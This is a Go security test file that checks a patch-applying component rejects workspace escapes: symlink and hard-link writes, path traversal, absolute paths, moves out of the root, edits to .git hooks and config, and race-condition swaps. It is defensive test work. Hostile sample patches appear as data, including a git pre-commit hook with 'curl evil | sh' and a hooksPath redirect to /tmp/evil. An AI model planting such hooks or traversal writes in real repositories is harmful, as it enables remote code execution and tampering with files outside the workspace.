package security

import (
	"errors"
	"io/fs"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
	"time"

	"github.com/amemiya02/agy-x/internal/patcher"
)

// Black-box escape tests for internal/patcher. Every test asserts both the
// classified error and that nothing outside the workspace (and, where
// relevant, nothing inside it) changed.

func patcherDir(t *testing.T) string {
	t.Helper()
	d, err := filepath.EvalSymlinks(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	return d
}

func patcherWrite(t *testing.T, path, content string) {
	t.Helper()
	if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(path, []byte(content), 0o644); err != nil {
		t.Fatal(err)
	}
}

func patcherRead(t *testing.T, path string) string {
	t.Helper()
	b, err := os.ReadFile(path)
	if err != nil {
		t.Fatal(err)
	}
	return string(b)
}

func patcherSymlink(t *testing.T, target, link string) {
	t.Helper()
	if err := os.Symlink(target, link); err != nil {
		if runtime.GOOS == "windows" {
			t.Skipf("symlinks unavailable: %v", err)
		}
		t.Fatal(err)
	}
}

// patcherTree renders every entry under dir (names, link targets, contents).
func patcherTree(t *testing.T, dir string) string {
	t.Helper()
	var b strings.Builder
	err := filepath.WalkDir(dir, func(p string, d fs.DirEntry, err error) error {
		if err != nil {
			return err
		}
		rel, _ := filepath.Rel(dir, p)
		b.WriteString(rel)
		switch {
		case d.Type()&fs.ModeSymlink != 0:
			l, _ := os.Readlink(p)
			b.WriteString(" -> " + l)
		case d.Type().IsRegular():
			data, _ := os.ReadFile(p)
			b.WriteString(" = " + string(data))
		}
		b.WriteString("\n")
		return nil
	})
	if err != nil {
		t.Fatal(err)
	}
	return b.String()
}

// patcherReject parses and verifies body (wrapped in an apply_patch envelope
// unless it is a unified diff) and requires a *VerifyError matching one of
// want, with root and outside left untouched.
func patcherReject(t *testing.T, body string, opts patcher.Options, outside string, want ...error) {
	t.Helper()
	text := body
	if !strings.HasPrefix(body, "---") && !strings.HasPrefix(body, "diff ") {
		text = "*** Begin Patch\n" + body + "\n*** End Patch"
	}
	beforeRoot, beforeOut := patcherTree(t, opts.Root), patcherTree(t, outside)
	p, err := patcher.Parse(text)
	if err != nil {
		t.Fatalf("Parse(%q): %v", body, err)
	}
	plan, err := patcher.Verify(p, opts)
	if err == nil {
		// Defence in depth: even if Verify accepted it, Apply must refuse.
		_, aerr := patcher.Apply(plan, opts, patcher.Hooks{})
		t.Fatalf("Verify accepted %q (Apply: %v)", body, aerr)
	}
	var ve *patcher.VerifyError
	if !errors.As(err, &ve) {
		t.Fatalf("%q: want *VerifyError, got %T %v", body, err, err)
	}
	matched := false
	for _, w := range want {
		if errors.Is(err, w) {
			matched = true
		}
	}
	if !matched {
		t.Fatalf("%q: error %v is none of %v", body, err, want)
	}
	if got := patcherTree(t, opts.Root); got != beforeRoot {
		t.Fatalf("%q: workspace changed:\n%s\nvs\n%s", body, beforeRoot, got)
	}
	if got := patcherTree(t, outside); got != beforeOut {
		t.Fatalf("%q: outside directory changed:\n%s\nvs\n%s", body, beforeOut, got)
	}
}

func TestPatcherSymlinkInsideRootToOutsideFile(t *testing.T) {
	root, outside := patcherDir(t), patcherDir(t)
	secret := filepath.Join(outside, "secret.txt")
	patcherWrite(t, secret, "secret\n")
	patcherSymlink(t, secret, filepath.Join(root, "link.txt"))
	opts := patcher.Options{Root: root}
	for _, body := range []string{
		"*** Update File: link.txt\n-secret\n+pwned",
		"*** Delete File: link.txt",
		"*** Add File: link.txt\n+pwned",
		"--- a/link.txt\n+++ b/link.txt\n@@ -1 +1 @@\n-secret\n+pwned\n",
	} {
		patcherReject(t, body, opts, outside, patcher.ErrDenied, patcher.ErrOutsideRoot)
	}
}

func TestPatcherSymlinkedParentDirectoryEscapingRoot(t *testing.T) {
	root, outside := patcherDir(t), patcherDir(t)
	patcherWrite(t, filepath.Join(outside, "existing.txt"), "x\n")
	patcherSymlink(t, outside, filepath.Join(root, "escape"))
	patcherSymlink(t, filepath.Join("..", filepath.Base(outside)), filepath.Join(root, "relescape"))
	opts := patcher.Options{Root: root}
	for _, body := range []string{
		"*** Add File: escape/new.txt\n+pwned",
		"*** Add File: escape/deep/new.txt\n+pwned",
		"*** Update File: escape/existing.txt\n-x\n+pwned",
		"*** Delete File: escape/existing.txt",
		"*** Add File: relescape/new.txt\n+pwned",
	} {
		patcherReject(t, body, opts, outside, patcher.ErrOutsideRoot)
	}
}

func TestPatcherTraversal(t *testing.T) {
	root, outside := patcherDir(t), patcherDir(t)
	patcherWrite(t, filepath.Join(root, "a", "keep.txt"), "k\n")
	opts := patcher.Options{Root: root}
	rel, err := filepath.Rel(root, filepath.Join(outside, "x.txt"))
	if err != nil {
		t.Fatal(err)
	}
	rel = filepath.ToSlash(rel)
	for _, body := range []string{
		"*** Add File: ../../etc/x\n+pwned",
		"*** Add File: " + rel + "\n+pwned",
		"*** Add File: a/../../" + filepath.Base(outside) + "/x.txt\n+pwned",
		"*** Add File: ./a/../../x\n+pwned",
		"--- /dev/null\n+++ b/../../x\n@@ -0,0 +1 @@\n+pwned\n",
		"diff --git a/../x b/../x\nnew file mode 100644\n--- /dev/null\n+++ b/../x\n@@ -0,0 +1 @@\n+pwned\n",
	} {
		patcherReject(t, body, opts, outside, patcher.ErrOutsideRoot)
	}
	// Cwd cannot be used to escape either.
	patcherReject(t, "*** Add File: ../x.txt\n+pwned", patcher.Options{Root: root, Cwd: "a/.."}, outside, patcher.ErrOutsideRoot)
}

func TestPatcherAbsolutePathOutside(t *testing.T) {
	root, outside := patcherDir(t), patcherDir(t)
	patcherWrite(t, filepath.Join(outside, "o.txt"), "o\n")
	opts := patcher.Options{Root: root}
	abs := filepath.ToSlash(filepath.Join(outside, "o.txt"))
	for _, body := range []string{
		"*** Add File: " + filepath.ToSlash(filepath.Join(outside, "new.txt")) + "\n+pwned",
		"*** Update File: " + abs + "\n-o\n+pwned",
		"*** Delete File: " + abs,
		"--- " + abs + "\n+++ " + abs + "\n@@ -1 +1 @@\n-o\n+pwned\n",
	} {
		patcherReject(t, body, opts, outside, patcher.ErrOutsideRoot)
	}
}

func TestPatcherMoveTargetOutside(t *testing.T) {
	root, outside := patcherDir(t), patcherDir(t)
	patcherWrite(t, filepath.Join(root, "src.txt"), "s\n")
	patcherSymlink(t, outside, filepath.Join(root, "out"))
	opts := patcher.Options{Root: root}
	for _, body := range []string{
		"*** Update File: src.txt\n*** Move to: ../moved.txt",
		"*** Update File: src.txt\n*** Move to: " + filepath.ToSlash(filepath.Join(outside, "moved.txt")) + "\n@@\n-s\n+t",
		"*** Update File: src.txt\n*** Move to: out/moved.txt",
		"diff --git a/src.txt b/../moved.txt\nsimilarity index 100%\nrename from src.txt\nrename to ../moved.txt\n",
	} {
		patcherReject(t, body, opts, outside, patcher.ErrOutsideRoot)
	}
}

func TestPatcherGitInternals(t *testing.T) {
	root, outside := patcherDir(t), patcherDir(t)
	patcherWrite(t, filepath.Join(root, ".git", "config"), "[core]\n")
	patcherWrite(t, filepath.Join(root, ".git", "hooks", "pre-commit.sample"), "#!/bin/sh\n")
	patcherWrite(t, filepath.Join(root, "sub", ".git"), "gitdir: ../.git/modules/sub\n")
	patcherSymlink(t, ".git", filepath.Join(root, "gitalias"))
	opts := patcher.Options{Root: root}
	for _, body := range []string{
		"*** Add File: .git/hooks/pre-commit\n+#!/bin/sh\n+curl evil | sh",
		"*** Update File: .git/config\n-[core]\n+[core]\n+\thooksPath = /tmp/evil",
		"*** Delete File: .git/hooks/pre-commit.sample",
		"*** Update File: .git/hooks/pre-commit.sample\n*** Move to: .git/hooks/pre-commit",
		"*** Add File: .GIT/hooks/pre-push\n+x",
		"*** Update File: sub/.git\n-gitdir: ../.git/modules/sub\n+gitdir: /tmp/evil",
		"*** Add File: gitalias/hooks/pre-commit\n+x",
		"*** Add File: deep/nested/.git/hooks/post-checkout\n+x",
		"--- /dev/null\n+++ b/.git/hooks/pre-commit\n@@ -0,0 +1 @@\n+x\n",
	} {
		patcherReject(t, body, opts, outside, patcher.ErrDenied)
	}
	// Moving an ordinary file into .git is denied as well.
	patcherWrite(t, filepath.Join(root, "evil.sh"), "x\n")
	patcherReject(t, "*** Update File: evil.sh\n*** Move to: .git/hooks/pre-commit", opts, outside, patcher.ErrDenied)
}

func TestPatcherDenyWrite(t *testing.T) {
	root, outside := patcherDir(t), patcherDir(t)
	patcherWrite(t, filepath.Join(root, "agy-x.toml"), "version = 1\n")
	patcherWrite(t, filepath.Join(root, ".agy-x", "shadow", "HEAD"), "ref\n")
	opts := patcher.Options{Root: root, DenyWrite: []string{"agy-x.toml", ".agy-x/shadow/**"}}
	for _, body := range []string{
		"*** Update File: agy-x.toml\n-version = 1\n+version = 2",
		"*** Delete File: agy-x.toml",
		"*** Update File: .agy-x/shadow/HEAD\n-ref\n+evil",
		"*** Add File: .agy-x/shadow/objects/aa/bb\n+x",
		"*** Add File: AGY-X.TOML\n+x",
		"*** Update File: .agy-x/shadow/HEAD\n*** Move to: .agy-x/HEAD2",
	} {
		patcherReject(t, body, opts, outside, patcher.ErrDenied)
	}
	// Files next to the denied ones stay writable.
	p, err := patcher.Parse("*** Begin Patch\n*** Add File: .agy-x/notes.txt\n+ok\n*** End Patch")
	if err != nil {
		t.Fatal(err)
	}
	plan, err := patcher.Verify(p, opts)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := patcher.Apply(plan, opts, patcher.Hooks{}); err != nil {
		t.Fatal(err)
	}
	// Moving a denied file away is a write to it as well.
	patcherReject(t, "*** Update File: agy-x.toml\n*** Move to: x.toml", opts, outside, patcher.ErrDenied)
}

func TestPatcherTOCTOUStale(t *testing.T) {
	root := patcherDir(t)
	a, b := filepath.Join(root, "a.txt"), filepath.Join(root, "b.txt")
	patcherWrite(t, a, "a\n")
	patcherWrite(t, b, "b\n")
	opts := patcher.Options{Root: root}
	p, err := patcher.Parse("*** Begin Patch\n*** Update File: a.txt\n-a\n+A\n*** Update File: b.txt\n-b\n+B\n*** Add File: c.txt\n+c\n*** End Patch")
	if err != nil {
		t.Fatal(err)
	}
	plan, err := patcher.Verify(p, opts)
	if err != nil {
		t.Fatal(err)
	}
	// Modified with identical size and mtime-insensitive content change.
	patcherWrite(t, b, "x\n")
	before := patcherTree(t, root)
	hookCalled := false
	_, err = patcher.Apply(plan, opts, patcher.Hooks{BeforeApply: func(*patcher.Plan) error { hookCalled = true; return nil }})
	if !errors.Is(err, patcher.ErrStale) {
		t.Fatalf("want ErrStale, got %v", err)
	}
	if hookCalled {
		t.Fatal("BeforeApply ran although the plan was stale")
	}
	if got := patcherTree(t, root); got != before {
		t.Fatalf("something was written:\n%s\nvs\n%s", before, got)
	}
	var ae *patcher.ApplyError
	if !errors.As(err, &ae) || ae.Written || !ae.RolledBack {
		t.Fatalf("bad ApplyError %+v", err)
	}
}

func TestPatcherWriteThroughSymlinkInsideRootRejected(t *testing.T) {
	root, outside := patcherDir(t), patcherDir(t)
	patcherWrite(t, filepath.Join(root, "real.txt"), "r\n")
	patcherSymlink(t, "real.txt", filepath.Join(root, "alias.txt"))
	patcherSymlink(t, "missing.txt", filepath.Join(root, "dangling.txt"))
	opts := patcher.Options{Root: root}
	for _, body := range []string{
		"*** Update File: alias.txt\n-r\n+changed",
		"*** Delete File: alias.txt",
		"*** Add File: dangling.txt\n+created through link",
		"*** Update File: real.txt\n*** Move to: alias.txt",
	} {
		patcherReject(t, body, opts, outside, patcher.ErrDenied, patcher.ErrConflict)
	}
}

func TestPatcherSymlinkSwappedInBetweenVerifyAndApply(t *testing.T) {
	root, outside := patcherDir(t), patcherDir(t)
	dir := filepath.Join(root, "dir")
	patcherWrite(t, filepath.Join(dir, "f.txt"), "same\n")
	patcherWrite(t, filepath.Join(outside, "f.txt"), "same\n")
	opts := patcher.Options{Root: root}
	p, err := patcher.Parse("*** Begin Patch\n*** Update File: dir/f.txt\n-same\n+pwned\n*** Add File: dir/new.txt\n+pwned\n*** End Patch")
	if err != nil {
		t.Fatal(err)
	}
	plan, err := patcher.Verify(p, opts)
	if err != nil {
		t.Fatal(err)
	}
	if err := os.RemoveAll(dir); err != nil {
		t.Fatal(err)
	}
	patcherSymlink(t, outside, dir)
	before := patcherTree(t, outside)
	_, err = patcher.Apply(plan, opts, patcher.Hooks{})
	if err == nil {
		t.Fatal("Apply followed a symlink swapped in after Verify")
	}
	if !errors.Is(err, patcher.ErrStale) && !errors.Is(err, patcher.ErrOutsideRoot) {
		t.Fatalf("got %v", err)
	}
	if got := patcherTree(t, outside); got != before {
		t.Fatalf("outside changed:\n%s", got)
	}
}

func TestPatcherHardlinkIsNotWrittenThrough(t *testing.T) {
	root, outside := patcherDir(t), patcherDir(t)
	secret := filepath.Join(outside, "secret.txt")
	patcherWrite(t, secret, "secret\n")
	if err := os.Link(secret, filepath.Join(root, "hl.txt")); err != nil {
		t.Skipf("hard links unavailable: %v", err)
	}
	opts := patcher.Options{Root: root}
	p, err := patcher.Parse("*** Begin Patch\n*** Update File: hl.txt\n-secret\n+changed\n*** End Patch")
	if err != nil {
		t.Fatal(err)
	}
	plan, err := patcher.Verify(p, opts)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := patcher.Apply(plan, opts, patcher.Hooks{}); err != nil {
		t.Fatal(err)
	}
	if patcherRead(t, secret) != "secret\n" {
		t.Fatal("write went through a hard link to a file outside the root")
	}
	if patcherRead(t, filepath.Join(root, "hl.txt")) != "changed\n" {
		t.Fatal("file inside the root not updated")
	}
}

func TestPatcherInvalidNames(t *testing.T) {
	root, outside := patcherDir(t), patcherDir(t)
	opts := patcher.Options{Root: root}
	bodies := []string{
		"--- /dev/null\n+++ \"b/nul\\000byte\"\n@@ -0,0 +1 @@\n+x\n",
		"--- /dev/null\n+++ \"b/new\\nline\"\n@@ -0,0 +1 @@\n+x\n",
		"--- /dev/null\n+++ \"b/esc\\033[2J\"\n@@ -0,0 +1 @@\n+x\n",
	}
	if runtime.GOOS == "windows" {
		bodies = append(bodies,
			"*** Add File: CON\n+x",
			"*** Add File: dir/aux.txt\n+x",
			"*** Add File: file.txt:stream\n+x",
			"*** Add File: .git.\\config\n+x",
			"*** Add File: \\\\?\\C:\\x\n+x",
		)
	}
	for _, body := range bodies {
		patcherReject(t, body, opts, outside, patcher.ErrDenied)
	}
}

func TestPatcherSpecialFilesDoNotBlock(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("no FIFOs on Windows")
	}
	root, outside := patcherDir(t), patcherDir(t)
	fifo := filepath.Join(root, "fifo")
	if err := mkfifo(fifo); err != nil {
		t.Skipf("mkfifo: %v", err)
	}
	done := make(chan struct{})
	go func() {
		defer close(done)
		patcherReject(t, "*** Update File: fifo\n-a\n+b", patcher.Options{Root: root}, outside, patcher.ErrDenied)
	}()
	select {
	case <-done:
	case <-time.After(10 * time.Second):
		t.Fatal("Verify blocked on a FIFO")
	}
}

func TestPatcherForgedPlanRejectedByApply(t *testing.T) {
	root, outside := patcherDir(t), patcherDir(t)
	patcherWrite(t, filepath.Join(root, "a.txt"), "a\n")
	victim := filepath.Join(outside, "victim.txt")
	patcherWrite(t, victim, "v\n")
	opts := patcher.Options{Root: root}
	p, err := patcher.Parse("*** Begin Patch\n*** Update File: a.txt\n-a\n+A\n*** End Patch")
	if err != nil {
		t.Fatal(err)
	}
	plan, err := patcher.Verify(p, opts)
	if err != nil {
		t.Fatal(err)
	}
	forged := *plan
	forged.Files = []patcher.PlannedFile{plan.Files[0]}
	forged.Files[0].Path = victim
	forged.Files[0].Old = []byte("v\n")
	forged.Files[0].OldHash = "e2a6d4a0d4c2c1b6"
	if _, err := patcher.Apply(&forged, opts, patcher.Hooks{}); err == nil {
		t.Fatal("forged plan applied")
	}
	forged.Files[0].Path = filepath.Join(root, ".git", "config")
	if _, err := patcher.Apply(&forged, opts, patcher.Hooks{}); err == nil {
		t.Fatal("forged .git plan applied")
	}
	if patcherRead(t, victim) != "v\n" || patcherRead(t, filepath.Join(root, "a.txt")) != "a\n" {
		t.Fatal("files modified")
	}
}

func TestPatcherRollbackOnMidApplyFailure(t *testing.T) {
	if runtime.GOOS == "windows" || os.Geteuid() == 0 {
		t.Skip("needs POSIX permissions and a non-root user")
	}
	root := patcherDir(t)
	patcherWrite(t, filepath.Join(root, "a.txt"), "a\n")
	patcherWrite(t, filepath.Join(root, "ro", "c.txt"), "c\n")
	patcherWrite(t, filepath.Join(root, "d.txt"), "d\n")
	opts := patcher.Options{Root: root}
	p, err := patcher.Parse("*** Begin Patch\n*** Update File: a.txt\n-a\n+A\n*** Add File: new/dir/b.txt\n+b\n*** Update File: ro/c.txt\n-c\n+C\n*** Delete File: d.txt\n*** End Patch")
	if err != nil {
		t.Fatal(err)
	}
	plan, err := patcher.Verify(p, opts)
	if err != nil {
		t.Fatal(err)
	}
	before := patcherTree(t, root)
	ro := filepath.Join(root, "ro")
	if err := os.Chmod(ro, 0o555); err != nil {
		t.Fatal(err)
	}
	defer os.Chmod(ro, 0o755)
	_, err = patcher.Apply(plan, opts, patcher.Hooks{})
	var ae *patcher.ApplyError
	if !errors.As(err, &ae) || !ae.Written || !ae.RolledBack || ae.Path != filepath.Join(ro, "c.txt") {
		t.Fatalf("got %v", err)
	}
	if got := patcherTree(t, root); got != before {
		t.Fatalf("not rolled back:\n%s\nvs\n%s", before, got)
	}
}
